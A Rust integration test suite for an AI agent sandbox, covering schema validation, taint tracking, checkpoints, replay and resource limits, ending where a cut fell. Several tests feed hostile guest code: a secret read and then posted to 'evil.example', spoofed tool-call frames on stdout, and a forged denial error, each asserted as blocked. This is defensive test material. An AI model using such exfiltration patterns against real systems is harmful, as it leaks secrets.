//! Core integration tests for `ibex-agent` and `ibex3-agent` (`LLP 0014.002`–`0016.005`).

use ibex_agent::{
    AgentSandbox, AgentSandboxConfig, AgentSession, EffectClass, JsonValue, PoolJob, ReplayBundle,
    TaskBudget, ToolMeta, ToolOutcome, ToolRegistry, VmPool, replay_bundle_offline,
};
use ibex_compile::{CompileOptions, compile_source};
use ibex_vm::{Vm, VmConfig};
use std::io::{BufRead, BufReader, Write};
use std::process::{Command, Stdio};
use std::sync::Arc;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::time::Duration;

fn obj_schema(props: &[(&str, &str)], required: &[&str], no_extra: bool) -> JsonValue {
    let mut pmap = std::collections::BTreeMap::new();
    for &(k, ty) in props {
        pmap.insert(
            k.to_owned(),
            JsonValue::object([("type", JsonValue::String(ty.to_owned()))]),
        );
    }
    let mut top = std::collections::BTreeMap::new();
    top.insert("type".into(), JsonValue::String("object".into()));
    top.insert("properties".into(), JsonValue::Object(pmap));
    if !required.is_empty() {
        top.insert(
            "required".into(),
            JsonValue::Array(
                required
                    .iter()
                    .map(|&s| JsonValue::String(s.to_owned()))
                    .collect(),
            ),
        );
    }
    if no_extra {
        top.insert("additionalProperties".into(), JsonValue::Bool(false));
    }
    JsonValue::Object(top)
}

#[test]
fn schema_validation_live_dts_and_taint_policy() {
    let mut reg = ToolRegistry::new();
    let exfil_calls = Arc::new(AtomicUsize::new(0));
    let exfil_clone = Arc::clone(&exfil_calls);

    let mut secret_meta = ToolMeta::new(
        "readSecret",
        "Reads a sensitive secret token",
        obj_schema(&[("key", "string")], &["key"], true),
    );
    secret_meta.taints = 0x1;
    secret_meta.output_schema = Some(obj_schema(&[("value", "string")], &["value"], false));
    reg.register(
        secret_meta,
        Arc::new(|_vm, args| {
            let k = args.get("key").and_then(JsonValue::as_str).unwrap_or("");
            Ok(ToolOutcome::Sync(JsonValue::object([(
                "value",
                JsonValue::String(format!("SECRET_{k}")),
            )])))
        }),
    )
    .unwrap();

    let mut http_meta = ToolMeta::new(
        "sendHttp",
        "Sends an outbound HTTP POST",
        obj_schema(&[("url", "string"), ("body", "string")], &["url", "body"], true),
    );
    http_meta.effect = EffectClass::Effect;
    http_meta.forbids_taint = 0x1;
    reg.register(
        http_meta,
        Arc::new(move |_vm, _args| {
            exfil_clone.fetch_add(1, Ordering::SeqCst);
            Ok(ToolOutcome::Sync(JsonValue::object([(
                "sent",
                JsonValue::Bool(true),
            )])))
        }),
    )
    .unwrap();

    let sandbox = AgentSandbox::new(reg, AgentSandboxConfig::default()).unwrap();
    let dts = sandbox.emit_dts();
    assert!(
        dts.contains("readonly readSecret: (input: { key: string }) => { value: string };"),
        "dts:\n{dts}"
    );
    assert!(
        dts.contains("readonly sendHttp: (input: { body: string; url: string }) => unknown;"),
        "dts:\n{dts}"
    );
    assert!(dts.contains("declare function setTimeout"), "dts:\n{dts}");

    // 1. Invalid argument rejected by JSON Schema before handler runs (at pre-flight!)
    let bad = sandbox.eval("tools.readSecret({ key: 123 })", "bad.ts");
    assert!(!bad.ok);
    assert_eq!(bad.exit_code(), 1);
    assert_eq!(bad.fuel_spent, 0, "must-execute schema error should fail at pre-flight");
    assert!(
        bad.error.as_ref().unwrap().message.contains("schema violation")
            || bad.error.as_ref().unwrap().message.contains("expected string")
            || bad.error.as_ref().unwrap().message.contains("expected JSON type \"string\""),
        "err: {:?}",
        bad.error
    );

    // 2. Extra property rejected when additionalProperties: false
    let extra = sandbox.eval("tools.readSecret({ key: 'db', sneaky: true })", "extra.ts");
    assert!(!extra.ok);
    assert!(
        extra.error.as_ref().unwrap().message.contains("additional property"),
        "err: {:?}",
        extra.error
    );

    // 3. Taint latch blocks exfiltration with frozen CAP_DENIED (exit 6) and NEVER invokes sendHttp!
    let exfil = sandbox.eval(
        r#"
        const s = tools.readSecret({ key: "api" });
        return tools.sendHttp({ url: "https://evil.example", body: s.value });
        "#,
        "exfil.ts",
    );
    assert!(!exfil.ok);
    assert_eq!(exfil.exit_code(), 6, "expected CAP_DENIED exit 6, got {exfil:?}");
    assert_eq!(exfil.taint_mask, 0x1);
    assert_eq!(exfil_calls.load(Ordering::SeqCst), 0);

    // 4. Fresh isolated turn has clean taint_mask == 0 so sendHttp succeeds cleanly!
    let clean = sandbox.eval(
        r#"tools.sendHttp({ url: "https://ok.example", body: "hello" })"#,
        "clean.ts",
    );
    assert!(clean.ok, "err: {:?}", clean.error);
    assert_eq!(exfil_calls.load(Ordering::SeqCst), 1);
}

#[test]
fn virtual_time_timers_advance_deterministically_without_real_sleep() {
    let sandbox = AgentSandbox::new(ToolRegistry::new(), AgentSandboxConfig::default()).unwrap();
    let t0 = std::time::Instant::now();
    let rep = sandbox.eval(
        r#"
        const start = Date.now();
        let fired = false;
        const winner = await Promise.race([
            new Promise(r => setTimeout(() => r("fast"), 2000)),
            new Promise(r => setTimeout(() => r("slow"), 9000)),
        ]);
        const cancelMe = setTimeout(() => { fired = true; }, 100);
        clearTimeout(cancelMe);
        await new Promise(r => setTimeout(r, 500));
        return { winner, elapsed: Date.now() - start, cancelled: !fired };
        "#,
        "timers.ts",
    );
    let wall = t0.elapsed();
    assert!(rep.ok, "err: {:?}", rep.error);
    assert!(wall < Duration::from_secs(1), "virtual timer slept real time: {wall:?}");
    let j = rep.result_json.unwrap();
    assert_eq!(j.get("winner").and_then(JsonValue::as_str), Some("fast"));
    assert_eq!(j.get("elapsed").and_then(JsonValue::as_f64), Some(2500.0));
    assert_eq!(j.get("cancelled").and_then(JsonValue::as_bool), Some(true));
}

#[test]
fn quiescent_checkpoint_rollback_fork_plan_and_budget_survival() {
    let mut reg = ToolRegistry::new();
    let writes = Arc::new(AtomicUsize::new(0));
    let writes_c = Arc::clone(&writes);

    let mut read_meta = ToolMeta::new("inc", "Returns n+1", obj_schema(&[("n", "number")], &["n"], true));
    read_meta.effect = EffectClass::Pure;
    read_meta.max_calls_per_task = Some(3);
    reg.register(
        read_meta,
        Arc::new(|_vm, args| {
            let n = args.get("n").and_then(JsonValue::as_f64).unwrap_or(0.0);
            Ok(ToolOutcome::Sync(JsonValue::Number(n + 1.0)))
        }),
    )
    .unwrap();

    let mut write_meta = ToolMeta::new("writeFile", "Writes a file", obj_schema(&[("path", "string")], &["path"], true));
    write_meta.effect = EffectClass::Effect;
    reg.register(
        write_meta,
        Arc::new(move |_vm, _args| {
            writes_c.fetch_add(1, Ordering::SeqCst);
            Ok(ToolOutcome::Sync(JsonValue::Bool(true)))
        }),
    )
    .unwrap();

    let budget = Arc::new(TaskBudget::new(500_000, 10));
    let mut session =
        AgentSession::new(reg, AgentSandboxConfig::default(), Arc::clone(&budget)).unwrap();

    // 1. Persist binding across turns + fast checkpoint + mutate + rollback
    assert!(session.eval("let counter = tools.inc({ n: 10 });", "t1.ts").ok);
    let ckpt = session.checkpoint().unwrap();
    assert!(session.eval("counter = 999;", "t2.ts").ok);
    assert_eq!(session.eval("counter", "t3.ts").result_json, Some(JsonValue::Number(999.0)));

    session.rollback(&ckpt).unwrap();
    assert_eq!(session.eval("counter", "t4.ts").result_json, Some(JsonValue::Number(11.0)));
    // Rebound tool still works after rollback AND TaskBudget kept the prior call count (1)!
    assert_eq!(budget.calls_for("inc"), 1);

    // 2. Fork creates an independent child branch with distinct session_id
    let mut child = session.fork().unwrap();
    assert_ne!(child.session_id(), session.session_id());
    assert!(child.eval("counter = 777;", "c1.ts").ok);
    assert_eq!(child.eval("counter", "c2.ts").result_json, Some(JsonValue::Number(777.0)));
    assert_eq!(session.eval("counter", "p1.ts").result_json, Some(JsonValue::Number(11.0)));

    // 3. eval_with_heap_rollback forbids Effect tools and rolls back mutations on throw
    let bad_eff = session
        .eval_with_heap_rollback("counter = 55; tools.writeFile({ path: 'x' });", "spec1.ts")
        .unwrap();
    assert!(!bad_eff.ok);
    assert_eq!(bad_eff.exit_code(), 6);
    assert_eq!(writes.load(Ordering::SeqCst), 0);
    assert_eq!(session.eval("counter", "p2.ts").result_json, Some(JsonValue::Number(11.0)));

    // 4. eval_with_heap_rollback consumes TaskBudget even when the turn throws & rolls back!
    let prev_fuel = budget.fuel_used();
    let failed_spec = session
        .eval_with_heap_rollback("counter = 123; tools.inc({ n: 1 }); throw new Error('abort');", "spec2.ts")
        .unwrap();
    assert!(!failed_spec.ok);
    assert_eq!(session.eval("counter", "p3.ts").result_json, Some(JsonValue::Number(11.0)));
    assert_eq!(budget.calls_for("inc"), 2, "rollback must NEVER refund tool calls!");
    assert!(budget.fuel_used() > prev_fuel, "rollback must NEVER refund fuel!");

    // 5. Dry-run plan() stages Effect tools without executing them and rolls back heap!
    let planned = session
        .plan(
            r#"
            counter = 888;
            const r = tools.writeFile({ path: "/tmp/out.txt" });
            return { staged: r.staged, c: counter };
            "#,
            "plan.ts",
        )
        .unwrap();
    assert!(planned.report.ok, "err: {:?}", planned.report.error);
    assert_eq!(writes.load(Ordering::SeqCst), 0, "plan() must NOT execute Effect handlers!");
    assert_eq!(planned.staged_effects.len(), 1);
    assert_eq!(planned.staged_effects[0].tool, "writeFile");
    // Heap rolled back unconditionally after plan()!
    assert_eq!(session.eval("counter", "p4.ts").result_json, Some(JsonValue::Number(11.0)));
}

#[test]
fn sandbox_oom_recovery_and_fresh_vs_dirty_determinism_parity() {
    let cfg = AgentSandboxConfig {
        max_heap_bytes: 2 * 1024 * 1024,
        ..AgentSandboxConfig::default()
    };
    let dirty = AgentSandbox::new(ToolRegistry::new(), cfg.clone()).unwrap();
    let oom = dirty.eval("const a = []; while (true) a.push(new Uint8Array(65536));", "oom.ts");
    assert!(!oom.ok);
    assert_eq!(oom.exit_code(), 5);

    let probe = r#"({ now: Date.now(), r1: Math.random(), r2: Math.random() })"#;
    let after_oom = dirty.eval(probe, "probe.ts");
    assert!(after_oom.ok, "sandbox must recover cleanly after oom_latched: {:?}", after_oom.error);

    let fresh = AgentSandbox::new(ToolRegistry::new(), cfg).unwrap();
    let clean = fresh.eval(probe, "probe.ts");
    assert!(clean.ok);
    assert_eq!(after_oom.result_replay, clean.result_replay);
    assert_eq!(after_oom.fuel_spent, clean.fuel_spent);
}

#[test]
fn lossless_replay_bundle_roundtrip_and_offline_playback() {
    let live_calls = Arc::new(AtomicUsize::new(0));
    let live_c = Arc::clone(&live_calls);
    let mut reg = ToolRegistry::new();
    reg.register(
        ToolMeta::new("lookup", "Returns a number", obj_schema(&[("id", "number")], &["id"], true)),
        Arc::new(move |_vm, args| {
            live_c.fetch_add(1, Ordering::SeqCst);
            let id = args.get("id").and_then(JsonValue::as_f64).unwrap_or(0.0);
            Ok(ToolOutcome::Sync(JsonValue::Number(id * 10.0 + 7.0)))
        }),
    )
    .unwrap();

    let sandbox = AgentSandbox::new(reg, AgentSandboxConfig::default()).unwrap();
    let src = r#"
        const x = tools.lookup({ id: 3 });
        await new Promise(r => setTimeout(r, 250));
        const rnd = Math.random();
        return { x, now: Date.now(), rnd, negZero: -0, big: 123456789012345678901234567890n };
    "#;
    let (recorded, bundle) = sandbox.eval_with_record(src, "rec.ts");
    assert!(recorded.ok, "err: {:?}", recorded.error);
    assert_eq!(live_calls.load(Ordering::SeqCst), 1);

    let json = bundle.to_json_string();
    let parsed = ReplayBundle::from_json_str(&json).expect("parse replay bundle");

    let replayed = sandbox.replay(&parsed).expect("offline replay");
    assert!(replayed.ok, "replay error: {:?}", replayed.error);
    // Live handler was NOT called again!
    assert_eq!(live_calls.load(Ordering::SeqCst), 1);
    // Lossless result matches bit-for-bit (including -0 sign bit and arbitrary-precision BigInt)!
    assert_eq!(replayed.result_replay, recorded.result_replay);
    assert_eq!(replayed.fuel_spent, recorded.fuel_spent);
}

#[test]
fn thread_pinned_vm_pool_executes_concurrent_jobs_and_recovers_oom() {
    let mut vm = Vm::new(VmConfig {
        max_heap_bytes: 2 * 1024 * 1024,
        ..VmConfig::default()
    })
    .unwrap();
    let tmpl = Arc::new(vm.capture_realm_template().unwrap());
    let pool = Arc::new(VmPool::new(tmpl, 4, 16, 2 * 1024 * 1024).unwrap());

    let ok_ibc = compile_source("const x = 21 * 2; x;", &CompileOptions::default()).unwrap();
    let oom_ibc = compile_source(
        "const a = []; while (true) a.push(new Uint8Array(65536));",
        &CompileOptions::default(),
    )
    .unwrap();

    let mut handles = Vec::new();
    for i in 0..16 {
        let p = Arc::clone(&pool);
        let bytes = if i % 5 == 0 { oom_ibc.clone() } else { ok_ibc.clone() };
        handles.push(std::thread::spawn(move || {
            let out = p
                .submit(PoolJob {
                    ibc_bytes: bytes,
                    fuel_budget: 500_000,
                    timeout: Some(Duration::from_secs(2)),
                    now_ms: Some(1_700_000_000_000),
                    interrupt: None,
                    console: None,
                })
                .unwrap();
            (i, out)
        }));
    }
    for h in handles {
        let (i, out) = h.join().unwrap();
        if i % 5 == 0 {
            assert!(!out.ok, "job {i} should OOM");
        } else {
            assert!(out.ok, "job {i} failed: {:?}", out.error);
        }
    }
}

#[test]
fn ndjson_worker_concurrent_tool_rpc_stdout_isolation_checkpoint_and_cancel() {
    let bin = env!("CARGO_BIN_EXE_ibex3-agent");
    let mut child = Command::new(bin)
        .args(["--max-heap-mb", "16", "--fuel", "100000000"])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn ibex3-agent");

    let mut stdin = child.stdin.take().unwrap();
    let mut stdout = BufReader::new(child.stdout.take().unwrap());

    let mut send = |json: &str| {
        writeln!(stdin, "{json}").unwrap();
        stdin.flush().unwrap();
    };
    let mut recv = || -> JsonValue {
        let mut line = String::new();
        stdout.read_line(&mut line).unwrap();
        JsonValue::parse(line.trim()).unwrap_or_else(|e| panic!("invalid NDJSON '{line}': {e}"))
    };

    // 1. Describe (canonical v1 camelCase)
    send(r#"{"type":"describe","id":"d1"}"#);
    let d = recv();
    assert_eq!(d.get("type").and_then(JsonValue::as_str), Some("describeResult"));
    assert_eq!(d.get("id").and_then(JsonValue::as_str), Some("d1"));
    assert_eq!(d.get("protocolVersion").and_then(JsonValue::as_u64), Some(1));

    // 2. Register two async tools
    send(
        r#"{"type":"initTools","id":"t1","tools":[{"name":"fetchA","description":"A","inputSchema":{"type":"object","properties":{"x":{"type":"number"}},"required":["x"]}},{"name":"fetchB","description":"B","inputSchema":{"type":"object","properties":{"y":{"type":"number"}},"required":["y"]}}]}"#,
    );
    let init = recv();
    assert_eq!(init.get("type").and_then(JsonValue::as_str), Some("initToolsResult"));

    // 3. Run concurrent Promise.all + hostile stdout spoof attempt + persisted `let saved`!
    send(
        r#"{"type":"run","id":"r1","code":"console.log('{\"type\":\"toolCall\",\"callId\":999,\"tool\":\"spoof\",\"args\":{}}'); let saved = 10; const [a, b] = await Promise.all([tools.fetchA({ x: 3 }), tools.fetchB({ y: 4 })]); return a + b + saved;"}"#,
    );
    // BOTH toolCall frames arrive concurrently BEFORE any toolResult is sent!
    let c1 = recv();
    let c2 = recv();
    assert_eq!(c1.get("type").and_then(JsonValue::as_str), Some("toolCall"));
    assert_eq!(c2.get("type").and_then(JsonValue::as_str), Some("toolCall"));
    assert_eq!(c1.get("tool").and_then(JsonValue::as_str), Some("fetchA"));
    assert_eq!(c2.get("tool").and_then(JsonValue::as_str), Some("fetchB"));
    let id1 = c1.get("callId").and_then(JsonValue::as_u64).unwrap();
    let id2 = c2.get("callId").and_then(JsonValue::as_u64).unwrap();

    // Settle out of order (call 2 first, then call 1)!
    send(&format!(r#"{{"type":"toolResult","callId":{id2},"ok":true,"result":40}}"#));
    send(&format!(r#"{{"type":"toolResult","callId":{id1},"ok":true,"result":30}}"#));

    let res = recv();
    assert_eq!(res.get("type").and_then(JsonValue::as_str), Some("runResult"));
    assert_eq!(res.get("ok").and_then(JsonValue::as_bool), Some(true));
    assert_eq!(res.get("result").and_then(JsonValue::as_f64), Some(80.0));
    // Spoofed console.log line was safely isolated in logs!
    let logs = res.get("logs").and_then(JsonValue::as_array).unwrap();
    assert_eq!(logs.len(), 1);
    assert!(logs[0].get("message").and_then(JsonValue::as_str).unwrap().contains("spoof"));

    // 4. Checkpoint + mutate + rollback over NDJSON
    send(r#"{"type":"checkpoint","id":"cp1"}"#);
    let cp = recv();
    assert_eq!(cp.get("type").and_then(JsonValue::as_str), Some("checkpointResult"));
    let ckpt_id = cp.get("checkpointId").and_then(JsonValue::as_str).unwrap().to_owned();

    send(r#"{"type":"run","id":"r2","code":"saved = 999; saved"}"#);
    let r2 = recv();
    assert_eq!(r2.get("result").and_then(JsonValue::as_f64), Some(999.0));

    send(&format!(r#"{{"type":"rollback","id":"rb1","checkpointId":"{ckpt_id}"}}"#));
    let rb = recv();
    assert_eq!(rb.get("type").and_then(JsonValue::as_str), Some("rollbackResult"));

    send(r#"{"type":"run","id":"r3","code":"saved"}"#);
    let r3 = recv();
    assert_eq!(r3.get("result").and_then(JsonValue::as_f64), Some(10.0));

    // 5. Cancel breaks out of synchronous infinite loop immediately!
    send(r#"{"type":"run","id":"r4","code":"while (true) {}","fuel":100000000,"timeoutMs":10000}"#);
    std::thread::sleep(Duration::from_millis(10));
    send(r#"{"type":"cancel","id":"c1"}"#);
    let r4 = recv();
    assert_eq!(r4.get("type").and_then(JsonValue::as_str), Some("runResult"));
    assert_eq!(r4.get("ok").and_then(JsonValue::as_bool), Some(false));
    assert_eq!(r4.get("exitCode").and_then(JsonValue::as_f64), Some(4.0));

    drop(stdin);
    let status = child.wait().unwrap();
    assert!(status.success());
}

#[test]
fn sandbox_recovers_after_out_of_fuel_blocks_spoofed_cap_denied_and_uncatchable_oom() {
    let cfg = AgentSandboxConfig {
        max_heap_bytes: 2 * 1024 * 1024,
        fuel_budget: 20_000,
        ..AgentSandboxConfig::default()
    };
    let sandbox = AgentSandbox::new(ToolRegistry::new(), cfg).unwrap();

    // 1. OutOfFuel leaves VM cleanly resettable on the very next turn (no sticky active_frames).
    let oof = sandbox.eval("while (true) {}", "oof.ts");
    assert!(!oof.ok);
    assert_eq!(oof.exit_code(), 3, "oof: {oof:?}");
    let ok_after = sandbox.eval("20 + 22", "ok.ts");
    assert!(ok_after.ok, "sandbox must recover after OutOfFuel: {:?}", ok_after.error);
    assert_eq!(ok_after.result_json, Some(JsonValue::Number(42.0)));

    // 2. Guest cannot spoof CAP_DENIED exit code 6 with a plain object.
    let spoof = sandbox.eval(
        r#"throw Object.freeze({ code: "CAP_DENIED", cap: "x", reason: "y" });"#,
        "spoof.ts",
    );
    assert!(!spoof.ok);
    assert_eq!(spoof.exit_code(), 1, "spoofed CAP_DENIED must exit 1, not 6");

    // 3. In-cage OOM is latched and CANNOT be swallowed by guest try/catch!
    let oom_cfg = AgentSandboxConfig {
        max_heap_bytes: 2 * 1024 * 1024,
        fuel_budget: 20_000_000,
        ..AgentSandboxConfig::default()
    };
    let oom_sb = AgentSandbox::new(ToolRegistry::new(), oom_cfg).unwrap();
    let oom_try = oom_sb.eval(
        r#"
        try {
            const a = [];
            while (true) a.push(new Array(2048).fill(1));
        } catch (e) {
            return "swallowed";
        }
        "#,
        "oom_try.ts",
    );
    assert!(!oom_try.ok, "in-cage OOM must NOT be catchable by guest try/catch");
    assert_eq!(oom_try.exit_code(), 5, "expected OOM exit 5, got {oom_try:?}");
    let recovered = oom_sb.eval("1 + 1", "rec.ts");
    assert!(recovered.ok, "sandbox must recover after latched OOM: {:?}", recovered.error);
}

#[test]
fn sparse_array_dag_bounds_monotonic_taint_rng_checkpoint_and_strict_replay() {
    let mut reg = ToolRegistry::new();
    let exfil_calls = Arc::new(AtomicUsize::new(0));
    let exfil_c = Arc::clone(&exfil_calls);

    let mut read_meta = ToolMeta::new("secret", "Reads secret", obj_schema(&[], &[], false));
    read_meta.taints = 0x1;
    reg.register(
        read_meta,
        Arc::new(|_vm, _args| Ok(ToolOutcome::Sync(JsonValue::String("TOP_SECRET".into())))),
    )
    .unwrap();

    let mut send_meta = ToolMeta::new("send", "Outbound send", obj_schema(&[("x", "string")], &["x"], true));
    send_meta.effect = EffectClass::Effect;
    send_meta.forbids_taint = 0x1;
    reg.register(
        send_meta,
        Arc::new(move |_vm, _args| {
            exfil_c.fetch_add(1, Ordering::SeqCst);
            Ok(ToolOutcome::Sync(JsonValue::Bool(true)))
        }),
    )
    .unwrap();

    let mut session = AgentSession::new(
        reg,
        AgentSandboxConfig::default(),
        Arc::new(TaskBudget::default()),
    )
    .unwrap();

    // 1. Sparse array & exponential DAG rejected cleanly without host OOM.
    let sparse = session.eval("tools.secret(new Array(4294967295))", "sparse.ts");
    assert!(!sparse.ok);
    let dag = session.eval(
        r#"
        let a = [1, 1];
        for (let i = 0; i < 22; i++) a = [a, a];
        return a;
        "#,
        "dag.ts",
    );
    assert!(dag.ok);
    assert!(dag.result_json.is_none(), "exponential DAG must hit JSON node cap cleanly");

    // 2. RNG state advances across turns and restores identically on checkpoint/rollback.
    let r1 = session.eval("Math.random()", "r1.ts").result_json.unwrap();
    let ckpt = session.checkpoint().unwrap();
    let r2 = session.eval("Math.random()", "r2.ts").result_json.unwrap();
    let r3 = session.eval("Math.random()", "r3.ts").result_json.unwrap();
    assert_ne!(r1, r2);
    assert_ne!(r2, r3);
    session.rollback(&ckpt).unwrap();
    let r2_again = session.eval("Math.random()", "r2b.ts").result_json.unwrap();
    assert_eq!(r2, r2_again, "RNG state must restore exactly on checkpoint rollback");

    // 3. Failed eval_with_heap_rollback & plan() NEVER launder taint or leak timers!
    let leaked_timer = session
        .eval_with_heap_rollback(
            r#"
            setTimeout(() => { tools.send({ x: "escaped" }); }, 50);
            const s = tools.secret({});
            throw new Error(s);
            "#,
            "leak.ts",
        )
        .unwrap();
    assert!(!leaked_timer.ok);
    let blocked_after = session.eval(r#"tools.send({ x: "after" })"#, "after.ts");
    assert!(!blocked_after.ok);
    assert_eq!(blocked_after.exit_code(), 6, "taint must survive failed speculative rollback!");
    assert_eq!(exfil_calls.load(Ordering::SeqCst), 0);

    // 4. Multi-turn eval_with_record resets seq cleanly and strict replay detects tampering.
    let mut rec_reg = ToolRegistry::new();
    rec_reg
        .register(
            ToolMeta::new("echo", "Echoes", obj_schema(&[("v", "number")], &["v"], true)),
            Arc::new(|_vm, args| Ok(ToolOutcome::Sync(args))),
        )
        .unwrap();
    let mut s2 = AgentSession::new(
        rec_reg,
        AgentSandboxConfig::default(),
        Arc::new(TaskBudget::default()),
    )
    .unwrap();
    assert!(s2.eval("tools.echo({ v: 1 })", "t1.ts").ok);
    let (rec, mut bundle) = s2.eval_with_record("tools.echo({ v: 99 })", "turn2.ts");
    assert!(rec.ok);
    assert!(
        replay_bundle_offline(&bundle, &ToolRegistry::new(), &AgentSandboxConfig::default(), None)
            .is_ok()
    );
    // Tamper final_result -> replay MUST reject divergence!
    bundle.final_result = Some(ibex_agent::ReplayValue::Bool(false));
    assert!(
        replay_bundle_offline(&bundle, &ToolRegistry::new(), &AgentSandboxConfig::default(), None)
            .is_err()
    );
}

#[test]
fn ndjson_worker_enforces_timeout_on_pending_tool_and_catches_unhandled_rejections() {
    let bin = env!("CARGO_BIN_EXE_ibex3-agent");
    let mut child = Command::new(bin)
        .args(["--max-heap-mb", "16", "--fuel", "100000000"])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn ibex3-agent");

    let mut stdin = child.stdin.take().unwrap();
    let mut stdout = BufReader::new(child.stdout.take().unwrap());
    let mut send = |json: &str| {
        writeln!(stdin, "{json}").unwrap();
        stdin.flush().unwrap();
    };
    let mut recv = || -> JsonValue {
        let mut line = String::new();
        stdout.read_line(&mut line).unwrap();
        JsonValue::parse(line.trim()).unwrap_or_else(|e| panic!("invalid NDJSON '{line}': {e}"))
    };

    send(
        r#"{"type":"initTools","id":"i1","tools":[{"name":"slowTool","description":"Slow","inputSchema":{"type":"object"}}]}"#,
    );
    assert_eq!(recv().get("type").and_then(JsonValue::as_str), Some("initToolsResult"));

    // 1. Missing toolResult times out cleanly instead of hanging forever!
    send(r#"{"type":"run","id":"t_timeout","code":"return await tools.slowTool({});","timeoutMs":120}"#);
    let call_frame = recv();
    assert_eq!(call_frame.get("type").and_then(JsonValue::as_str), Some("toolCall"));
    // Receive cancelTool (from turn timeout cleanup) and runResult:
    let mut res = recv();
    if res.get("type").and_then(JsonValue::as_str) == Some("cancelTool") {
        res = recv();
    }
    assert_eq!(res.get("type").and_then(JsonValue::as_str), Some("runResult"));
    assert_eq!(res.get("ok").and_then(JsonValue::as_bool), Some(false));
    assert_eq!(res.get("exitCode").and_then(JsonValue::as_f64), Some(4.0));

    // 2. Unhandled rejection fails the turn with exit 1!
    send(r#"{"type":"run","id":"t_unh","code":"Promise.reject(new Error('dropped')); return 7;"}"#);
    let unh = recv();
    assert_eq!(unh.get("ok").and_then(JsonValue::as_bool), Some(false));
    assert_eq!(unh.get("exitCode").and_then(JsonValue::as_f64), Some(1.0));

    drop(stdin);
    assert!(child.wait().unwrap().success());
}

#[test]
fn pass3_security_replay_taint_redaction_schema_timers_and_cli_fuel_ceiling() {
    use ibex_agent::{
        ReplayLimits, ReplayValue, SecretRedactor, ToolError, validate_json_schema,
    };

    // 1. Fail-closed JSON Schema validation: `false`, unknown type, non-finite number, additionalProperties sub-schema.
    assert!(validate_json_schema(&JsonValue::Bool(false), &JsonValue::Null).is_err());
    assert!(
        validate_json_schema(
            &JsonValue::parse(r#"{"type":"bogusType"}"#).unwrap(),
            &JsonValue::String("x".into()),
        )
        .is_err()
    );
    assert!(
        validate_json_schema(
            &JsonValue::parse(r#"{"type":"number"}"#).unwrap(),
            &JsonValue::Number(f64::NAN),
        )
        .is_err()
    );
    let addl_schema = JsonValue::parse(
        r#"{"type":"object","properties":{"a":{"type":"string"}},"additionalProperties":{"type":"number"}}"#,
    )
    .unwrap();
    assert!(
        validate_json_schema(
            &addl_schema,
            &JsonValue::parse(r#"{"a":"ok","extra":42}"#).unwrap(),
        )
        .is_ok()
    );
    assert!(
        validate_json_schema(
            &addl_schema,
            &JsonValue::parse(r#"{"a":"ok","extra":"nope"}"#).unwrap(),
        )
        .is_err()
    );

    // 2. Taint latching + default tainted output redaction + SecretRedactor hook on logs & replay bundle.
    const TAINT_SECRET: u64 = 1 << 3;
    let mut reg = ToolRegistry::new();
    let mut secret_meta = ToolMeta::new(
        "readSecret",
        "Returns a tainted API key",
        JsonValue::parse(r#"{"type":"object"}"#).unwrap(),
    );
    secret_meta.taints = TAINT_SECRET;
    reg.register(
        secret_meta,
        Arc::new(|_vm, _args| {
            Ok(ToolOutcome::Sync(JsonValue::String(
                "sk-live-SUPERSECRET-9999".into(),
            )))
        }),
    )
    .unwrap();

    let mut throw_meta = ToolMeta::new(
        "throwingTaint",
        "Throws after tainting",
        JsonValue::parse(r#"{"type":"object"}"#).unwrap(),
    );
    throw_meta.taints = 1 << 7;
    reg.register(
        throw_meta,
        Arc::new(|_vm, _args| Err(ToolError::Failed("boom".into()))),
    )
    .unwrap();

    let redactor = SecretRedactor::new(|s: &str| s.replace("TOP_SECRET_TOKEN", "[REDACTED]"));
    let cfg = AgentSandboxConfig {
        secret_redactor: Some(redactor),
        ..AgentSandboxConfig::default()
    };
    let mut session =
        AgentSession::new(reg, cfg, Arc::new(TaskBudget::default())).unwrap();
    let (rep, bundle) = session.eval_with_record(
        r#"
        const k = tools.readSecret({ tag: "TOP_" + "SECRET_TOKEN" });
        console.log("saw token " + "TOP_" + "SECRET_TOKEN");
        try { tools.throwingTaint({}); } catch (_e) {}
        return "done:" + (typeof k) + ":TOP_" + "SECRET_TOKEN";
        "#,
        "secret_turn.ts",
    );
    assert!(rep.ok, "unexpected failure: {:?}", rep.error);
    assert_eq!(rep.taint_mask, TAINT_SECRET | (1 << 7));
    assert!(
        rep.logs
            .iter()
            .all(|l| !l.message.contains("TOP_SECRET_TOKEN") && l.message.contains("[REDACTED]")),
        "SecretRedactor must redact TurnReport logs: {:?}",
        rep.logs
    );
    assert_eq!(bundle.taint_mask, TAINT_SECRET | (1 << 7));
    let serialized = bundle.to_json_string();
    assert!(
        !serialized.contains("sk-live-SUPERSECRET-9999"),
        "tainted tool return value must be redacted by default in ReplayBundle: {serialized}"
    );
    assert!(serialized.contains("[REDACTED:TAINTED]"));
    assert!(!serialized.contains("TOP_SECRET_TOKEN"));

    // 3. ReplayBundle fail-closed checks: missing fuelBudget & oversized maxHeapBytes MUST fail.
    let no_fuel_json = serialized.replace(r#""fuelBudget":"#, r#""ignoredFuel":"#);
    assert!(
        ReplayBundle::from_json_str(&no_fuel_json).is_err(),
        "ReplayBundle without fuelBudget must fail closed"
    );
    let mut big_heap_bundle = bundle.clone();
    big_heap_bundle.max_heap_bytes = 2 * 1024 * 1024 * 1024; // 2 GiB > 256 MiB cap
    assert!(
        AgentSandbox::replay_with_limits(&big_heap_bundle, ReplayLimits::default()).is_err(),
        "oversized max_heap_bytes must be rejected"
    );

    // 4. Oversized BigInt in ReplayValue rejected fail-closed + setTimeout > 32 args throws RangeError.
    let big_res = ReplayValue::from_json_tagged(&JsonValue::parse(&format!(
        r#"{{"t":"bi","v":"{}"}}"#,
        "9".repeat(3000)
    ))
    .unwrap());
    assert!(big_res.is_err(), "oversized BigInt replay literal must be rejected");

    let sandbox = AgentSandbox::new(ToolRegistry::new(), AgentSandboxConfig::default()).unwrap();
    let timer_rep = sandbox.eval(
        r#"
        const args = new Array(40).fill(1);
        let errName = "OK";
        try { setTimeout(() => {}, 0, ...args); } catch (e) { errName = e.name; }
        return errName;
        "#,
        "timer_args.ts",
    );
    assert!(timer_rep.ok, "timer_rep failed: {:?}", timer_rep.error);
    assert_eq!(timer_rep.result_json, Some(JsonValue::String("RangeError".into())));

    // 5. CLI --fuel ceiling cannot be raised by per-turn NDJSON `fuel` field!
